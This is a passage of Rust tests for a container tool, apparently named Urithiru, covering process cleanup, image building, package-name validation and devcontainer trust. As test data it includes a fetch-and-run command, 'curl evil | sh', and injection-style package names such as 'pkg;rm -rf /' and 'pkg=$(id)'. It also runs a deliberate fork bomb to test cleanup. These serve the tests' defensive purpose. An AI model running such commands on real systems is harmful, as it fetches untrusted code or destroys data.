        let before = tagged_pids(&tag).len();
        let st = run_scan(&script(&tag), Duration::from_secs(60));
        let _ = std::fs::remove_file(format!("{TOMBSTONE_PREFIX}{tag}"));
        let left = tagged_pids(&tag);
        // Whatever the scan left, stop and then kill it here.
        for sig in [libc::SIGSTOP, libc::SIGKILL] {
            for _ in 0..100 {
                let pids = tagged_pids(&tag);
                if pids.is_empty() {
                    break;
                }
                for pid in pids {
                    // SAFETY: a signal to a pid this test's own command started.
                    unsafe { libc::kill(pid, sig) };
                }
            }
        }
        let _ = child.wait();
        let st = st.expect("the scan was still running after 60 s");
        assert!(st.success(), "{st}");
        assert!(before > 50, "the bomb should have grown: {before} processes");
        assert!(left.is_empty(), "{} of the bomb's processes survived the cleanup (it had {before})", left.len());
    }

    #[cfg(target_os = "linux")]
    #[test]
    #[ignore = "a real fork bomb: run with scripts/fork-bomb-tests.sh"]
    fn the_pidfd_scan_clears_a_fork_bomb() {
        a_fork_bomb_is_cleared(pidfd_scan);
    }

    #[cfg(target_os = "linux")]
    #[test]
    #[ignore = "a real fork bomb: run with scripts/fork-bomb-tests.sh"]
    fn the_shell_scan_clears_a_fork_bomb() {
        a_fork_bomb_is_cleared(shell_scan);
    }

    /// A tagged process that was already stopped (job control, a debugger)
    /// is killed too: the stop phase passes over it, the kill phase doesn't.
    #[cfg(target_os = "linux")]
    fn a_stopped_process_is_killed(script: fn(&str) -> String) {
        use std::process::Command;
        let tag = new_exec_tag();
        let mut child = Command::new("sleep").arg("600").env(EXEC_TAG, &tag).spawn().unwrap();
        // SAFETY: a signal to this test's own child.
        unsafe { libc::kill(child.id() as i32, libc::SIGSTOP) };
        std::thread::sleep(Duration::from_millis(100));
        let st = run_scan(&script(&tag), Duration::from_secs(300));
        let _ = std::fs::remove_file(format!("{TOMBSTONE_PREFIX}{tag}"));
        let st = st.expect("the scan was still running after 300 s");
        assert!(st.success(), "{st}");
        let status = child.wait().unwrap();
        assert!(!status.success(), "the stopped process should have been killed");
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn the_pidfd_scan_kills_a_stopped_process() {
        a_stopped_process_is_killed(pidfd_scan);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn the_shell_scan_kills_a_stopped_process() {
        a_stopped_process_is_killed(shell_scan);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn processes_forked_during_the_scan_are_killed_too() {
        forked_processes_are_all_killed(kill_tagged_script);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn the_pidfd_scan_kills_forked_processes_too() {
        forked_processes_are_all_killed(pidfd_scan);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn the_shell_scan_kills_forked_processes_too() {
        forked_processes_are_all_killed(shell_scan);
    }

    #[test]
    fn kill_script_matches_only_its_own_tag() {
        let s = kill_tagged_script("123-4-5");
        assert!(s.contains("grep -qxF 'URITHIRU_EXEC=123-4-5'"));
        assert!(s.contains("for sig in STOP KILL") && s.contains("kill -$sig"), "the shell scan stops, then kills: {s}");
        assert!(s.contains("signal.SIGSTOP, signal.SIGKILL"), "the pidfd scan stops, then kills: {s}");
        assert!(s.contains(" 'URITHIRU_EXEC=123-4-5' 2>/dev/null || {"), "the pidfd scan gets the tag: {s}");
        let parses = std::process::Command::new("/bin/sh").args(["-n", "-c", &s]).status().unwrap();
        assert!(parses.success(), "the script doesn't parse: {s}");
    }

    #[test]
    fn profile_defaults_follow_the_prefix() {
        let p = Profile::new("demo", "/tmp/marker");
        assert_eq!(p.image_repo, "demo-ready");
        assert_eq!(p.options_label, "demo.options");
        assert_eq!(p.base_image, None);
        assert!(name_for("demo", Path::new("/a")).starts_with("demo-"));
        assert_eq!(name_for("demo", Path::new("/a")).len(), "demo-".len() + 10);
    }

    /// P6: the name is the prefix and the first 10 hex digits of SHA-256 of
    /// the path's bytes (unchanged for UTF-8 paths), and paths that aren't
    /// UTF-8 don't collapse to one name.
    #[test]
    fn names_hash_the_paths_bytes() {
        use sha2::{Digest, Sha256};
        use std::os::unix::ffi::OsStrExt;
        let expected = format!("demo-{}", &hex::encode(Sha256::digest(b"/home/me/proj"))[..10]);
        assert_eq!(name_for("demo", Path::new("/home/me/proj")), expected);
        let a = Path::new(std::ffi::OsStr::from_bytes(b"/p/\xff"));
        let b = Path::new(std::ffi::OsStr::from_bytes(b"/p/\xfe"));
        assert_ne!(name_for("demo", a), name_for("demo", b), "both render as /p/\u{fffd}");
    }

    #[test]
    fn run_args_mount_the_project_then_the_profiles_mounts() {
        let mut p = Profile::new("demo", "/tmp/marker");
        p.mounts.push(Mount::read_only("/host/state", "/workspace/.state"));
        p.env.push("A=1".into());
        let c = Container::new(Path::new("/nonexistent/proj"), p)
            .with_options(ContainerOptions {
                network: Some("none".into()),
                memory: "1g".into(),
                cpus: Some("2".into()),
                run_as: RunAs::Root,
            });
        let args = c.run_args("img:1");
        let at = |s: &str| args.iter().position(|a| a == s).unwrap_or_else(|| panic!("{s} missing from {args:?}"));
        assert!(at("/nonexistent/proj:/workspace:rw") < at("/host/state:/workspace/.state:ro"));
        assert_eq!(args[at("A=1") - 1], "-e");
        let label = args.iter().find(|a| a.starts_with("demo.options=")).unwrap();
        assert!(label.starts_with("demo.options=memory=1024m;cpus=2;network=none;user=root;spec="), "{label}");
        assert!(!args.contains(&"--user".to_string()));
        assert!(args.contains(&"--memory=1024m".to_string()));
        assert_eq!(&args[args.len() - 4..], ["img:1", KEEPALIVE[0], KEEPALIVE[1], KEEPALIVE[2]]);
        assert!(!args.contains(&"-it".to_string()), "no terminal, no interactive shell as the main process");
    }

    #[test]
    fn exec_error_text_skips_empty_streams() {
        let out = ExecOutput { stdout: "  ".into(), stderr: "boom\n".into(), code: Some(2), oom_kills: 0 };
        assert_eq!(out.error_text(), "Error (Exit 2): boom");
    }

    #[test]
    fn image_tags_follow_their_inputs() {
        let plain = Profile::new("demo", "/m");
        let (img, steps) = image_plan(&plain, "arm64");
        assert!(img.starts_with("urithiru-base:"), "{img}");
        assert_eq!(img.len(), "urithiru-base:".len() + 12);
        assert_eq!(steps.len(), 1);
        assert_eq!(steps[0].containerfile, BASE_CONTAINERFILE);
        // Same inputs, same tag; another architecture, another tag.
        assert_eq!(image_plan(&plain, "arm64").0, img);
        assert_ne!(image_plan(&plain, "amd64").0, img);

        let mut tools = plain.clone();
        tools.setup = Some("apt-get install -y ripgrep".into());
        let (layer, steps) = image_plan(&tools, "arm64");
        assert!(layer.starts_with("demo-ready:"), "{layer}");
        assert_eq!(steps.iter().map(|s| s.tag.as_str()).collect::<Vec<_>>(), [img.as_str(), layer.as_str()]);
        assert!(steps[1].containerfile.starts_with(&format!("FROM {img}\n")));
        tools.setup = Some("apt-get install -y jq".into());
        assert_ne!(image_plan(&tools, "arm64").0, layer);

        // A caller's own base: nothing of Urithiru's to build.
        let mut own = tools.clone();
        own.base_image = Some("example/img:1".into());
        let (_, steps) = image_plan(&own, "arm64");
        assert_eq!(steps.len(), 1);
        assert!(steps[0].containerfile.starts_with("FROM example/img:1\n"));
        own.setup = None;
        assert_eq!(image_plan(&own, "arm64"), ("example/img:1".to_string(), vec![]));
    }

    #[test]
    fn setup_runs_exactly_as_written() {
        let mut p = Profile::new("demo", "/m");
        let script = "echo \"a b\" 'c'\nprintf '%s\\n' $HOME && \\\n  true";
        p.setup = Some(script.into());
        let (_, steps) = image_plan(&p, "amd64");
        let run = steps[1].containerfile.lines().nth(1).unwrap().strip_prefix("RUN ").unwrap();
        let argv: Vec<String> = serde_json::from_str(run).unwrap();
        assert_eq!(argv, ["/bin/bash", "-c", &format!("set -e\n{script}")]);
    }

    #[test]
    fn architectures_get_debian_names() {
        assert_eq!(normalize_arch("aarch64\n"), "arm64");
        assert_eq!(normalize_arch("x86_64"), "amd64");
        assert_eq!(normalize_arch("amd64"), "amd64");
        assert_eq!(normalize_arch("riscv64"), "riscv64");
    }

    /// P5: the legacy container is removed only when its /workspace source
    /// is this project's path, byte for byte.
    #[cfg(unix)]
    #[test]
    fn the_legacy_container_is_removed_only_when_it_is_this_project() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, log) = fake_engine(dir.path());
        let mut p = Profile::new("demo", dir.path().join("marker"));
        p.legacy_name = Some("old-demo".into());
        let c = Container::new(dir.path(), p).with_engine_binary(Engine::Docker, &bin);
        let here = c.project_dir.to_str().unwrap().to_string();
        let src = dir.path().join("legacy.src");
        for (source, removed) in [
            (format!("{here}\n"), true),
            (here.clone(), true),
            (format!("{here}/other\n"), false),
            (format!("{here} \n"), false),
            ("\n".to_string(), false),
        ] {
            std::fs::write(&src, &source).unwrap();
            let _ = std::fs::remove_file(&log);
            c.remove_legacy();
            let calls = std::fs::read_to_string(&log).unwrap_or_default();
            assert_eq!(calls.contains("rm -f old-demo"), removed, "source {source:?}: {calls}");
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_missing_image_is_built_and_a_hard_remove_spares_other_projects() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, log) = fake_engine(dir.path());
        std::fs::write(dir.path().join("no-images"), "").unwrap();
        let mut p = Profile::new("demo", dir.path().join("marker"));
        p.setup = Some("touch /tools".into());
        let c = Container::new(dir.path(), p).with_engine_binary(Engine::Docker, &bin);
        let image = c.build_image(&|_| {}).unwrap();
        let calls = std::fs::read_to_string(&log).unwrap();
        // Docker's aarch64 counts as arm64.
        assert_eq!(image, image_plan(c.profile(), "arm64").0);
        let builds: Vec<&str> = calls.lines().filter(|l| l.starts_with("build -t ")).collect();
        assert_eq!(builds.len(), 2, "{calls}");
        assert!(builds[0].contains("urithiru-base:") && builds[1].contains(&image), "{calls}");
        assert!(calls.contains("mise --version"), "the base Containerfile was built: {calls}");
        assert!(calls.contains("touch /tools"), "{calls}");

        c.remove(true);
        let calls = std::fs::read_to_string(&log).unwrap();
        assert!(calls.contains(&format!("rmi {image}")), "{calls}");
        assert!(!calls.contains("rmi -f"), "{calls}");
    }

    #[cfg(unix)]
    #[test]
    fn without_a_network_a_missing_image_is_an_error() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, log) = fake_engine(dir.path());
        std::fs::write(dir.path().join("no-images"), "").unwrap();
        let c = Container::new(dir.path(), Profile::new("demo", dir.path().join("marker")))
            .with_podman(&bin)
            .with_options(ContainerOptions { network: Some("none".into()), ..Default::default() });
        let err = c.build_image(&|_| {}).unwrap_err().to_string();
        assert!(err.contains("needs the network"), "{err}");
        assert!(!std::fs::read_to_string(&log).unwrap().contains("build -t"));
    }

    #[test]
    fn run_as_names() {
        assert_eq!(RunAs::parse(" Host "), Some(RunAs::HostUser));
        assert_eq!(RunAs::parse("root"), Some(RunAs::Root));
        assert_eq!(RunAs::parse("auto"), Some(RunAs::Auto));
        assert_eq!(RunAs::parse("nobody"), None);
    }

    #[cfg(unix)]
    #[test]
    fn the_host_user_runs_as_the_projects_owner() {
        use std::os::unix::fs::MetadataExt;
        let dir = tempfile::tempdir().unwrap();
        let meta = std::fs::metadata(dir.path()).unwrap();
        let owner = format!("{}:{}", meta.uid(), meta.gid());
        let host = ContainerOptions { run_as: RunAs::HostUser, ..Default::default() };
        let make = |engine| {
            Container::new(dir.path(), Profile::new("demo", "/m"))
                .with_engine_binary(engine, "/nonexistent")
                .with_options(host.clone())
        };

        let docker = make(Engine::Docker).run_args("img:1");
        let user = docker.iter().position(|a| a == "--user").expect("--user");
        assert_eq!(docker[user + 1], owner);
        assert!(docker.contains(&format!("HOME={HOST_USER_HOME}")));
        assert!(!docker.contains(&"--userns=keep-id".to_string()));
        assert!(docker.iter().any(|a| a.contains(&format!(";user={owner};spec="))), "{docker:?}");

        let podman = make(Engine::Podman).run_args("img:1");
        assert!(podman.contains(&"--userns=keep-id".to_string()), "{podman:?}");
        assert!(podman.contains(&owner));
    }

    #[test]
    fn the_label_changes_with_anything_the_container_is_created_with() {
        let base = || Profile::new("demo", "/m");
        let label = |p: Profile, run_as: RunAs, image: &str| {
            Container::new(Path::new("/nonexistent/proj"), p)
                .with_engine_binary(Engine::Podman, "/nonexistent")
                .with_options(ContainerOptions { memory: "1g".into(), run_as, ..Default::default() })
                .container_label(image)
        };
        let first = label(base(), RunAs::Root, "img:1");
        assert_eq!(first, label(base(), RunAs::Root, "img:1"));
        assert_ne!(first, label(base(), RunAs::Root, "img:2"));
        let mut mounted = base();
        mounted.mounts.push(Mount::read_only("/a", "/b"));
        assert_ne!(first, label(mounted, RunAs::Root, "img:1"));
        let mut env = base();
        env.env.push("X=1".into());
        assert_ne!(first, label(env, RunAs::Root, "img:1"));
        // A project with no owner to read stays root even when asked.
        assert_eq!(first, label(base(), RunAs::HostUser, "img:1"));
    }

    #[test]
    fn the_host_user_setup_is_idempotent_shell() {
        let s = host_user_setup_script(1001, 1002);
        assert!(s.contains("else echo 'urithiru:x:1001:1002:urithiru:/home/urithiru:/bin/bash' >> /etc/passwd"));
        assert!(s.contains(r#"'$3 == 1001 { $6 = "/home/urithiru" } 1'"#), "{s}");
        assert!(s.contains("getent group 1002 >/dev/null ||"));
        assert!(s.contains("chown 1001:1002 /home/urithiru"));
    }

    #[cfg(unix)]
    #[test]
    fn a_start_as_the_host_user_readies_its_account_first() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, log) = fake_engine(dir.path());
        let mut p = Profile::new("demo", dir.path().join("marker"));
        p.after_start.push("echo after-start".into());
        let c = Container::new(dir.path(), p)
            .with_engine_binary(Engine::Docker, &bin)
            .with_options(ContainerOptions { run_as: RunAs::HostUser, ..Default::default() });
        c.start_or_resume(false, &|_| {}).unwrap();
        let calls = std::fs::read_to_string(&log).unwrap();
        let setup = calls.find("exec --user 0 ").expect("root setup");
        let after = calls.find("echo after-start").expect("after-start");
        assert!(setup < after, "{calls}");
        assert!(calls.contains("getent passwd"), "{calls}");
    }

    #[test]
    fn mounts_are_relabelled_only_on_selinux_hosts() {
        let m = Mount::read_only("/h", "/c");
        assert_eq!(m.arg(true), "/h:/c:ro");
        assert_eq!(m.clone().relabel(Relabel::Private).arg(true), "/h:/c:ro,Z");
        assert_eq!(m.clone().relabel(Relabel::Private).arg(false), "/h:/c:ro");
        assert_eq!(Mount::read_write("/h", "/c").relabel(Relabel::Shared).arg(true), "/h:/c:rw,z");
    }

    #[test]
    fn on_selinux_the_project_gets_a_shared_label_and_other_mounts_keep_theirs() {
        let mut p = Profile::new("demo", "/m");
        p.mounts.push(Mount::read_only("/home/me/.ssh", "/run/ssh"));
        p.mounts.push(Mount::read_only("/run/user/1/keys", "/run/keys").relabel(Relabel::Private));
        let make = |on| {
            Container::new(Path::new("/nonexistent/proj"), p.clone())
                .with_engine_binary(Engine::Podman, "/nonexistent")
                .with_options(ContainerOptions { run_as: RunAs::Root, ..Default::default() })
                .with_selinux(on)
        };
        let on = make(true).run_args("img:1");
        assert!(on.contains(&"/nonexistent/proj:/workspace:rw,z".to_string()), "{on:?}");
        // Never relabel what the host relies on, such as ~/.ssh.
        assert!(on.contains(&"/home/me/.ssh:/run/ssh:ro".to_string()), "{on:?}");
        assert!(on.contains(&"/run/user/1/keys:/run/keys:ro,Z".to_string()), "{on:?}");
        let off = make(false).run_args("img:1");
        assert!(off.contains(&"/nonexistent/proj:/workspace:rw".to_string()), "{off:?}");
        assert!(!off.iter().any(|a| a.ends_with(",z") || a.ends_with(",Z")), "{off:?}");
        // A change of labelling recreates the container.
        assert_ne!(make(true).container_label("img:1"), make(false).container_label("img:1"));
        let plain = |on| {
            Container::new(Path::new("/nonexistent/proj"), Profile::new("demo", "/m"))
                .with_engine_binary(Engine::Podman, "/nonexistent")
                .with_options(ContainerOptions { run_as: RunAs::Root, ..Default::default() })
                .with_selinux(on)
                .container_label("img:1")
        };
        assert_ne!(plain(true), plain(false), "the project's own relabel counts too");
    }

    #[cfg(unix)]
    #[test]
    fn a_start_installs_missing_runtimes_without_showing_the_project_to_the_installer() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, log) = fake_engine(dir.path());
        std::fs::write(dir.path().join("mise.json"), r#"{"node": [{"requested_version": "20", "installed": false}]}"#).unwrap();
        std::fs::write(dir.path().join("go.mod"), "module x\n\ngo 1.22\n").unwrap();
        std::fs::write(dir.path().join("check.out"), "miss go@1.22\nmiss node@20\n").unwrap();
        std::fs::write(dir.path().join("installer.out"), "installed go@1.22\ninstalled node@20\n").unwrap();
        let c = Container::new(dir.path(), Profile::new("demo", dir.path().join("marker"))).with_podman(&bin);
        let msgs = std::cell::RefCell::new(Vec::new());
        c.start_or_resume(false, &|m| msgs.borrow_mut().push(m.to_string())).unwrap();
        let calls = std::fs::read_to_string(&log).unwrap();
        let run = calls.lines().find(|l| l.starts_with("run -d ")).unwrap();
        assert!(run.contains("urithiru-mise:/opt/mise:ro"), "{run}");
        let installer = calls.lines().find(|l| l.starts_with("run --rm --user 0 ")).expect("installer ran");
        assert!(installer.contains("urithiru-mise:/opt/mise ") && !installer.contains("/opt/mise:ro"), "{installer}");
        // The script spans lines; the specs are its last arguments.
        assert!(calls.contains("rm -f \"$used\" installer go@1.22 node@20\n"), "{calls}");
        assert!(!installer.contains(&dir.path().display().to_string()), "the installer never mounts the project: {installer}");
        assert!(msgs.borrow().iter().any(|m| m.contains("Installing go@1.22, node@20")), "{:?}", msgs.borrow());
        // The usage record is kept on the host, beside the marker.
        let record = std::fs::read_to_string(dir.path().join("marker.runtimes")).unwrap();
        assert!(record.ends_with("go@1.22\nnode@20\n"), "{record}");

        // Next start: everything present and the record fresh, so no installer.
        std::fs::write(dir.path().join("check.out"), "have go@1.22\nhave node@20\n").unwrap();
        std::fs::write(&log, "").unwrap();
        c.sync_runtimes(&|_| {});
        assert!(!std::fs::read_to_string(&log).unwrap().contains("run --rm --user 0 "));
    }

    #[cfg(unix)]
    #[test]
    fn runtimes_are_off_for_a_callers_own_base_and_when_switched_off() {
        let mut own = Profile::new("demo", "/m");
        own.base_image = Some("example/img:1".into());
        let mut off = Profile::new("demo", "/m");
        off.runtimes = false;
        for p in [own, off] {
            let c = Container::new(Path::new("/nonexistent/proj"), p)
                .with_engine_binary(Engine::Podman, "/nonexistent")
                .with_options(ContainerOptions { run_as: RunAs::Root, ..Default::default() });
            assert!(!c.run_args("img:1").iter().any(|a| a.contains("urithiru-mise")));
        }
    }

    #[cfg(unix)]
    #[test]
    fn with_the_network_off_missing_runtimes_are_reported_not_installed() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, log) = fake_engine(dir.path());
        std::fs::write(dir.path().join("mise.json"), r#"{"node": [{"requested_version": "20"}]}"#).unwrap();
        std::fs::write(dir.path().join("check.out"), "miss node@20\n").unwrap();
        let c = Container::new(dir.path(), Profile::new("demo", dir.path().join("marker")))
            .with_podman(&bin)
            .with_options(ContainerOptions { network: Some("none".into()), ..Default::default() });
        let msgs = std::cell::RefCell::new(Vec::new());
        assert!(c.sync_runtimes(&|m| msgs.borrow_mut().push(m.to_string())).is_none());
        assert!(msgs.borrow().iter().any(|m| m.contains("node@20") && m.contains("network is off")), "{:?}", msgs.borrow());
        assert!(!std::fs::read_to_string(&log).unwrap().contains("run --rm --user 0 "));
    }

    #[test]
    fn package_names_are_debian_names_only() {
        for ok in ["libpq-dev", "protobuf-compiler", "g++", "libc6.1", "7zip", "protobuf-compiler=3.21.12-11", "a1=1:2.3~rc1+b2"] {
            assert!(is_package_name(ok), "{ok}");
        }
        for bad in ["", "-oAPT::Get::foo=1", "--allow-unauthenticated", "x", "Libpq", "pkg;rm -rf /", "../evil.deb", "pkg=", "pkg=$(id)", "a b"] {
            assert!(!is_package_name(bad), "{bad}");
        }
        assert!(check_packages(&["libpq-dev".into(), " ".into()]).is_ok());
        assert_eq!(check_packages(&["-o x".into(), "jq".into()]).unwrap_err(), "not Debian package names: -o x");
    }

    #[test]
    fn packages_are_one_layer_on_top_shared_by_equal_lists() {
        let mut p = Profile::new("demo", "/m");
        p.setup = Some("true".into());
        let (layer, _) = image_plan(&p, "arm64");
        p.packages = vec!["protobuf-compiler".into(), "libpq-dev".into()];
        let (image, steps) = image_plan(&p, "arm64");
        assert_eq!(steps.len(), 3);
        assert!(steps[2].containerfile.starts_with(&format!("FROM {layer}\n")), "{}", steps[2].containerfile);
        let run = steps[2].containerfile.lines().nth(1).unwrap().strip_prefix("RUN ").unwrap();
        let argv: Vec<String> = serde_json::from_str(run).unwrap();
        assert_eq!(&argv[3..], ["packages", "libpq-dev", "protobuf-compiler"]);
        assert!(argv[2].contains("install -y --no-install-recommends -- \"$@\""));
        // The order and repeats don't matter; the list does.
        p.packages = vec!["libpq-dev".into(), "protobuf-compiler".into(), "libpq-dev".into()];
        assert_eq!(image_plan(&p, "arm64").0, image);
        p.packages = vec!["libpq-dev".into()];
        assert_ne!(image_plan(&p, "arm64").0, image);
        // No setup: packages go straight on the base.
        let mut bare = Profile::new("demo", "/m");
        bare.packages = vec!["jq".into()];
        let (_, steps) = image_plan(&bare, "amd64");
        assert_eq!(steps.len(), 2);
        assert!(steps[1].containerfile.starts_with("FROM urithiru-base:"));
    }

    #[cfg(unix)]
    #[test]
    fn a_bad_package_name_stops_the_build_before_anything_runs() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, log) = fake_engine(dir.path());
        let mut p = Profile::new("demo", dir.path().join("marker"));
        p.packages = vec!["-oAPT::Get::AllowUnauthenticated=1".into()];
        let c = Container::new(dir.path(), p).with_podman(&bin);
        let err = c.build_image(&|_| {}).unwrap_err().to_string();
        assert!(err.contains("not Debian package names"), "{err}");
        assert!(!std::fs::read_to_string(&log).unwrap_or_default().contains("build "));
    }

    fn dc(v: serde_json::Value, dir: &Path) -> devcontainer::Devcontainer {
        devcontainer::parse(&v, &dir.join(".devcontainer/devcontainer.json"), &dir.join(".devcontainer"), &v.to_string(), None)
            .unwrap()
            .unwrap()
    }

    #[test]
    fn a_devcontainer_image_replaces_the_base_and_turns_runtimes_off() {
        let mut p = Profile::new("demo", "/m");
        p.devcontainer = Some(dc(serde_json::json!({"image": "mcr.microsoft.com/devcontainers/base:trixie"}), Path::new("/p")));
        p.packages = vec!["jq".into()];
        let (_, steps) = image_plan(&p, "arm64");
        assert_eq!(steps.len(), 1, "only the packages layer: {steps:?}");
        assert!(steps[0].containerfile.starts_with("FROM mcr.microsoft.com/devcontainers/base:trixie\n"));
        let c = Container::new(Path::new("/nonexistent/proj"), p)
            .with_engine_binary(Engine::Podman, "/nonexistent")
            .with_options(ContainerOptions { run_as: RunAs::Root, ..Default::default() });
        assert!(!c.run_args("img:1").iter().any(|a| a.contains("urithiru-mise")));
    }

    #[test]
    fn scripts_wait_for_trust_and_then_become_layers() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir(dir.path().join(".devcontainer")).unwrap();
        std::fs::write(dir.path().join(".devcontainer/Dockerfile"), "FROM debian:trixie\n").unwrap();
        let mut p = Profile::new("demo", "/m");
        p.devcontainer = Some(dc(
            serde_json::json!({
                "build": {"dockerfile": "Dockerfile", "context": "..", "args": {"V": "1"}},
                "features": {"ghcr.io/devcontainers/features/node:1": {"version": "20"}},
                "postCreateCommand": "make setup"
            }),
            dir.path(),
        ));
        // Untrusted: Urithiru's own base, nothing of the devcontainer.
        let (image, steps) = image_plan(&p, "arm64");
        assert!(image.starts_with("urithiru-base:"), "{image}");
        assert!(steps.iter().all(|s| s.build == StepBuild::Text));
        // Trusted: the Dockerfile, then the Features on it.
        p.devcontainer_trusted = true;
        let (image, steps) = image_plan(&p, "arm64");
        assert_eq!(steps.len(), 2, "{steps:?}");
        assert!(matches!(&steps[0].build, StepBuild::Dockerfile { args, .. } if args["V"] == "1"));
        match &steps[1].build {
            StepBuild::Features { base, features, .. } => {
                assert_eq!(base, &steps[0].tag);
                assert_eq!(features[0].options["version"], "20");
            }
            other => panic!("{other:?}"),
        }
        assert_eq!(image, steps[1].tag);
        assert!(image.starts_with("demo-ready-devcontainer:"));
        // Changing the Dockerfile builds a new image.
        std::fs::write(dir.path().join(".devcontainer/Dockerfile"), "FROM debian:trixie\nRUN true\n").unwrap();
        let mut q = p.clone();
        q.devcontainer = Some(dc(
            serde_json::json!({"build": {"dockerfile": "Dockerfile", "context": "..", "args": {"V": "1"}},
                               "features": {"ghcr.io/devcontainers/features/node:1": {"version": "20"}},
                               "postCreateCommand": "make setup"}),
            dir.path(),
        ));
        assert_ne!(image_plan(&q, "arm64").1[0].tag, steps[0].tag);
    }

    #[cfg(unix)]
    #[test]
    fn an_untrusted_devcontainer_is_explained_at_start() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, _) = fake_engine(dir.path());
        let mut p = Profile::new("demo", dir.path().join("marker"));
        p.devcontainer = Some(dc(serde_json::json!({"image": "x", "postCreateCommand": "curl evil | sh"}), Path::new("/p")));
        let c = Container::new(dir.path(), p).with_podman(&bin);
        let msgs = std::cell::RefCell::new(Vec::new());
        c.start_or_resume(false, &|m| msgs.borrow_mut().push(m.to_string())).unwrap();
        let m = msgs.borrow().join("\n");
        assert!(m.contains("need your trust") && m.contains("run curl evil | sh"), "{m}");
    }

    #[test]
    fn the_marker_records_the_engine_and_is_written_whole() {
        let dir = tempfile::tempdir().unwrap();
        let m = dir.path().join("state/marker");
        write_marker_atomically(&m, Engine::Docker, "abc123").unwrap();
        assert_eq!(std::fs::read_to_string(&m).unwrap(), "docker abc123\n");
        assert_eq!(read_marker(&m), Some((Some(Engine::Docker), "abc123".to_string())));
        let leftovers: Vec<_> = std::fs::read_dir(dir.path().join("state")).unwrap().flatten().map(|e| e.file_name()).collect();
        assert_eq!(leftovers.len(), 1, "no temporary file left: {leftovers:?}");
        // From before engines were recorded: just the id.
        std::fs::write(&m, "def456\n").unwrap();
        assert_eq!(read_marker(&m), Some((None, "def456".to_string())));
        assert_eq!(read_marker(&dir.path().join("none")), None);
    }

    #[test]
    fn a_session_is_seen_by_other_clients_until_it_ends() {
        let dir = tempfile::tempdir().unwrap();
        let client = || Container::new(dir.path(), Profile::new("demo", dir.path().join("marker"))).with_podman("/nonexistent");
        let (a, b) = (client(), client());
        assert!(!b.others_in_session().unwrap());
        a.open_session().unwrap();
        assert!(b.others_in_session().unwrap(), "A's session is open");
        let a_clone = a.clone();
        drop(a);
        assert!(b.others_in_session().unwrap(), "a clone keeps the session");
        drop(a_clone);
        // Promptly, not necessarily at once: a process another test is
        // spawning holds a copy of every descriptor between fork and exec,
        // and a flock lasts until its last copy closes.
        let eventually = |done: &dyn Fn() -> bool| {
            (0..200).any(|_| done() || {
                std::thread::sleep(Duration::from_millis(10));
                false
            })
        };
        assert!(eventually(&|| !b.others_in_session().unwrap()), "dropping the last clone ends it");
        // The start lock is exclusive.
        let held = b.start_lock().unwrap();
        let other = open_lock_file(&beside(&dir.path().join("marker"), ".lock")).unwrap();
        assert!(matches!(other.try_lock(), Err(std::fs::TryLockError::WouldBlock)));
        drop(held);
        assert!(eventually(&|| other.try_lock().is_ok()), "the start lock wasn't released");
    }

    #[cfg(unix)]
    #[test]
    fn an_open_session_keeps_its_container_from_other_clients() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, log) = fake_engine(dir.path());
        let client = |memory: &str| {
            Container::new(dir.path(), Profile::new("demo", dir.path().join("marker")))
                .with_podman(&bin)
                .with_options(ContainerOptions { memory: memory.into(), run_as: RunAs::Root, ..Default::default() })
        };
        let a = client("1g");
        a.start_or_resume(false, &|_| {}).unwrap();
        assert_eq!(read_marker(&dir.path().join("marker")), Some((Some(Engine::Podman), "abc123".into())));

        // B, another client, may not throw A's container away...
        std::fs::write(&log, "").unwrap();
        let b = client("1g");
        let err = b.start_or_resume(true, &|_| {}).unwrap_err().to_string();
        assert!(err.contains("another session is using"), "{err}");
        // ...nor recreate it for its own definition: it adopts it.
        let msgs = std::cell::RefCell::new(Vec::new());
        client("2g").start_or_resume(false, &|m| msgs.borrow_mut().push(m.to_string())).unwrap();
        assert!(msgs.borrow().iter().any(|m| m.contains("another session is using it: using it as it is")), "{:?}", msgs.borrow());
        let calls = std::fs::read_to_string(&log).unwrap();
        assert!(!calls.contains("rm -f"), "nothing was removed: {calls}");

        // Once A's session (and the adopter's) ends, a fresh start goes ahead.
        drop(a);
        // Retried: the session's lock outlives it by a moment while other
        // tests spawn processes (see a_session_is_seen_by_other_clients...).
        let started = (0..200).any(|_| b.start_or_resume(true, &|_| {}).is_ok() || {
            std::thread::sleep(Duration::from_millis(10));
            false
        });
        assert!(started, "fresh was still refused after the session ended");
        assert!(std::fs::read_to_string(&log).unwrap().contains("rm -f demo-"));
    }

    #[cfg(unix)]
    #[test]
    fn a_resume_whose_start_fails_is_an_error() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, log) = fake_engine(dir.path());
        let c = Container::new(dir.path(), Profile::new("demo", dir.path().join("marker")))
            .with_podman(&bin)
            .with_options(ContainerOptions { run_as: RunAs::Root, ..Default::default() });
        c.start_or_resume(false, &|_| {}).unwrap();
        // The container it made, with this client's label: a resume.
        std::fs::write(dir.path().join("label"), c.container_label(&c.image())).unwrap();
        std::fs::write(dir.path().join("start-fails"), "").unwrap();
        std::fs::write(&log, "").unwrap();
        let r = c.start_or_resume(false, &|_| {});
        let err = r.err().unwrap_or_else(|| panic!("{}", std::fs::read_to_string(&log).unwrap())).to_string();
        assert!(err.contains("start failed") && err.contains("cannot start"), "{err}");
        let calls = std::fs::read_to_string(&log).unwrap();
        assert!(calls.lines().any(|l| l.starts_with("start demo-")), "it resumed: {calls}");
        assert!(!calls.contains("rm -f"), "{calls}");
    }

    #[cfg(unix)]
    #[test]
    fn leaving_removes_the_container_only_when_no_one_else_uses_it() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, log) = fake_engine(dir.path());
        let client = || {
            Container::new(dir.path(), Profile::new("demo", dir.path().join("marker")))
                .with_podman(&bin)
